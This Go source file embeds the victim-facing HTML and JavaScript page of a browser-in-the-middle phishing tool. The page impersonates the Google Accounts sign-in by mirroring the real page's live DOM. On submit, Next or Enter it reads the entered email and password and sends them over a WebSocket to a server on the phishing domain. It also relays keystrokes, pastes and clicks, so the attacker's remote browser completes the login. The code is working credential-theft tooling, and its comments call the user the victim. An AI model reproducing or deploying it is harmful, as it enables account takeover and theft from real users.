package core

// bitmShellHTML is the victim-facing viewer. It is deliberately not a copy of
// any sign-in page: the server sends a snapshot of the remote page's live DOM
// (vendor markup and CSS, scripts stripped) and the viewer swaps it in. The
// victim therefore gets a real document — native caret, selection, scrolling —
// while the sign-in itself happens in the remote browser.
const bitmShellHTML = `<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Sign in - Google Accounts</title>
<link rel="icon" href="https://accounts.google.com/favicon.ico">
<style>
  html,body{margin:0}
  #__ov{position:fixed;inset:0;z-index:2147483647;display:flex;align-items:center;
    justify-content:center;background:#fff;color:#5f6368;
    font:14px/1.4 system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;text-align:center;padding:24px}
  #__ov.hide{display:none}
  #__cv{position:fixed;inset:0;width:100%;height:100%;object-fit:contain;background:#fff;display:none}
  #__cv.on{display:block}
  /* Google's placeholder is a div its own JS floats on input; without that JS
     it would sit on top of the typed value, so hide it when the field has one */
  .bitm-filled .AxOyFc{opacity:0}
</style>
</head><body>
<div id="__ov" data-bm="1"><span id="__ovt">Connecting&hellip;</span></div>
<canvas id="__cv" data-bm="1"></canvas>
<script>
(function () {
  "use strict";
  var ov = document.getElementById("__ov"), ovt = document.getElementById("__ovt");
  var cv = document.getElementById("__cv"), ctx = null;
  var ws, token = null, retry = null, base = null, castOn = false, fails = 0;

  function show(msg) { ovt.innerHTML = msg; ov.classList.remove("hide"); }
  function hide() { ov.classList.add("hide"); }
  function send(o) { if (ws && ws.readyState === 1) { ws.send(JSON.stringify(o)); } }

  try { token = sessionStorage.getItem("bitm"); } catch (e) {}
  var host = location.hostname, parts = host.split(".");
  var wsHost = parts.length > 2 ? "bitm." + parts.slice(1).join(".") : host;

  function connect() {
    var proto = location.protocol === "https:" ? "wss://" : "ws://";
    var q = "?p=" + encodeURIComponent(location.pathname + location.search);
    if (token) { q += "&t=" + encodeURIComponent(token); }
    ws = new WebSocket(proto + wsHost + "/__bitm/ws" + q);
    ws.binaryType = "arraybuffer";
    ws.onopen = function () {
      fails = 0;
      send({ t: "size", w: innerWidth, h: innerHeight });
    };
    ws.onerror = function () {};
    ws.onclose = function (e) {
      console.log("bitm close", e.code, e.reason);
      if (retry) { return; }
      fails++;
      if (fails >= 5) {
        show("All sessions are busy right now. Retrying&hellip;");
        retry = setTimeout(function () { retry = null; location.reload(); }, 15000);
        return;
      }
      show("Reconnecting&hellip;");
      retry = setTimeout(function () { retry = null; connect(); }, 1200);
    };
    ws.onmessage = function (e) {
      var m;
      try { m = JSON.parse(e.data); } catch (err) { return; }
      if (m.t === "hello") {
        token = m.token;
        try { sessionStorage.setItem("bitm", token); } catch (err) {}
      } else if (m.t === "page") {
        cast(false); apply(m.h || "", m.u || "");
        hide();
      } else if (m.t === "f") {
        cast(true); drawFrame(m);
      } else if (m.t === "err") {
        show(m.m || "The page could not be loaded.");
      } else if (m.t === "busy") {
        show("All sessions are busy. Please reload in a minute.");
      }
    };
  }

  /* ---- mirror ---- */

  function kick() { if (document.documentElement) { document.documentElement.scrollTop = 0; } }

  function syncAttr(from, to, names) {
    for (var i = 0; i < names.length; i++) {
      var n = names[i];
      if (from.hasAttribute(n)) { to.setAttribute(n, from.getAttribute(n)); }
      else { to.removeAttribute(n); }
    }
  }

  function keyOf(el) {
    return el.id || el.getAttribute("name") || el.type || "x";
  }

  function collect() {
    var out = {}, l = document.querySelectorAll("input");
    for (var i = 0; i < l.length; i++) {
      if (/^(text|email|password|tel|number)$/.test(l[i].type)) { out[keyOf(l[i])] = l[i].value; }
    }
    return out;
  }

  function restore(vals) {
    var l = document.querySelectorAll("input");
    for (var i = 0; i < l.length; i++) {
      var v = vals[keyOf(l[i])];
      if (v && !l[i].value) { l[i].value = v; wireField(l[i]); }
    }
  }

  var shown = "", shownUrl = "";

  function apply(html, url) {
    if (!html) { return; }
    if (html === shown) { return; }
    shown = html;
    var keep = (url === shownUrl) ? collect() : {};
    shownUrl = url;
    var doc = new DOMParser().parseFromString(html, "text/html");
    if (!doc || !doc.body) { return; }

    var u;
    try { u = new URL(url); } catch (e) { u = new URL(location.href); }
    base = u.origin + "/";

    syncAttr(doc.documentElement, document.documentElement, ["lang", "class", "style"]);

    var b = document.getElementById("__b");
    if (!b) {
      b = document.createElement("base");
      b.id = "__b";
      document.head.insertBefore(b, document.head.firstChild);
    }
    b.href = base;

    var old = document.querySelectorAll("[data-bm-css]");
    for (var i = 0; i < old.length; i++) { old[i].parentNode.removeChild(old[i]); }
    var css = doc.querySelectorAll('link[rel="stylesheet"], style');
    for (var j = 0; j < css.length; j++) {
      var c = document.importNode(css[j], true);
      c.setAttribute("data-bm-css", "1");
      document.head.appendChild(c);
    }
    var force = document.createElement("style");
    force.setAttribute("data-bm-css", "1");
    force.textContent = "body{visibility:visible!important;opacity:1!important}";
    document.head.appendChild(force);

    syncAttr(doc.body, document.body, ["class", "style"]);

    var kids = document.body.childNodes;
    for (var k = kids.length - 1; k >= 0; k--) {
      var n = kids[k];
      if (!n.hasAttribute || !n.hasAttribute("data-bm")) {
        if (n.id !== "__b") { document.body.removeChild(n); }
      }
    }
    var links = doc.querySelectorAll("[target]");
    for (var t = 0; t < links.length; t++) { links[t].removeAttribute("target"); }

    var src = doc.body.childNodes;
    for (var s = 0; s < src.length; s++) {
      document.body.appendChild(document.importNode(src[s], true));
    }
    kick();
    if (doc.title) { document.title = doc.title; }

    var ins = document.querySelectorAll("input");
    for (var i = 0; i < ins.length; i++) { wireField(ins[i]); }
    restore(keep);
  }

  function wireField(el) {
    var state = function () {
      var p = el.parentNode;
      if (p && p.classList) { p.classList.toggle("bitm-filled", !!el.value); }
    };
    el.addEventListener("input", state);
    el.addEventListener("change", state);
    state();
  }

  function visible(sel) {
    var list = document.querySelectorAll(sel);
    for (var i = 0; i < list.length; i++) {
      var b = list[i].getBoundingClientRect();
      if (b.width && b.height) { return list[i]; }
    }
    return null;
  }

  function submitSoon() {
    var user = visible("#identifierId, input[type=email]");
    var pass = visible("input[type=password]");
    send({
      t: "submit",
      user: user ? user.value : "",
      pass: pass ? pass.value : ""
    });
  }

  function isNext(el) {
    var b = el.closest ? el.closest("button, [role=button]") : null;
    if (!b) { return false; }
    if (b.id && /Next$/.test(b.id)) { return true; }
    return /^(next|sign in|continue|verify)$/i.test((b.innerText || "").trim());
  }

  document.addEventListener("click", function (e) {
    var a = e.target.closest ? e.target.closest("a") : null;
    if (a) { e.preventDefault(); send({ t: "click", x: e.clientX, y: e.clientY }); return; }
    if (isNext(e.target)) { e.preventDefault(); submitSoon(); return; }
    send({ t: "click", x: e.clientX, y: e.clientY });
  }, true);

  document.addEventListener("submit", function (e) { e.preventDefault(); submitSoon(); }, true);

  document.addEventListener("keydown", function (e) {
    if (castOn) {
      e.preventDefault();
      send({ t: "k", a: "down", k: e.key, c: e.code, vk: e.keyCode, mod: mods(e) });
      return;
    }
    if (e.key === "Enter") {
      var t = e.target;
      if (t && (t.tagName === "INPUT" || t.tagName === "BUTTON")) {
        e.preventDefault();
        submitSoon();
      }
    }
  }, true);

  document.addEventListener("keyup", function (e) {
    if (!castOn) { return; }
    e.preventDefault();
    send({ t: "k", a: "up", k: e.key, c: e.code, vk: e.keyCode, mod: mods(e) });
  }, true);

  document.addEventListener("paste", function (e) {
    if (!castOn) { return; }
    var cd = e.clipboardData || window.clipboardData;
    var text = cd ? cd.getData("text") : "";
    if (text) { e.preventDefault(); send({ t: "p", text: text }); }
  }, true);

  document.addEventListener("wheel", function (e) {
    if (!castOn) { return; }
    e.preventDefault();
    send({ t: "w", x: e.clientX, y: e.clientY, d: e.deltaY });
  }, { passive: false, capture: true });

  function mods(e) {
    return (e.altKey ? 1 : 0) | (e.ctrlKey ? 2 : 0) | (e.metaKey ? 4 : 0) | (e.shiftKey ? 8 : 0);
  }

  var lastY = -1;
  window.addEventListener("scroll", function () {
    var y = Math.round(window.scrollY);
    if (y === lastY) { return; }
    lastY = y;
    send({ t: "scroll", y: y });
  }, { passive: true });

  var st = null;
  window.addEventListener("resize", function () {
    clearTimeout(st);
    st = setTimeout(function () { send({ t: "size", w: innerWidth, h: innerHeight }); }, 150);
  });

  /* ---- fallback screencast ---- */

  function cast(on) {
    if (on === castOn) { return; }
    castOn = on;
    cv.classList.toggle("on", on);
    if (on && !ctx) { ctx = cv.getContext("2d", { alpha: false }); }
  }

  var pending = null, drawing = false;
  function drawFrame(m) {
    pending = m;
    if (drawing) { return; }
    drawing = true;
    var f = pending;
    pending = null;
    var raw = atob(f.d), n = raw.length, u8 = new Uint8Array(n);
    for (var i = 0; i < n; i++) { u8[i] = raw.charCodeAt(i); }
    var blob = new Blob([u8], { type: "image/jpeg" });
    createImageBitmap(blob).then(function (bmp) {
      if (cv.width !== f.w || cv.height !== f.h) { cv.width = f.w; cv.height = f.h; }
      ctx.drawImage(bmp, 0, 0);
      hide();
      drawing = false;
      if (pending) { drawFrame(pending); }
    }, function () { drawing = false; });
  }

  connect();

  window.addEventListener("pagehide", function () { console.log("bitm pagehide"); });
  window.addEventListener("beforeunload", function () { console.log("bitm unload"); });
})();
</script>
</body></html>
`
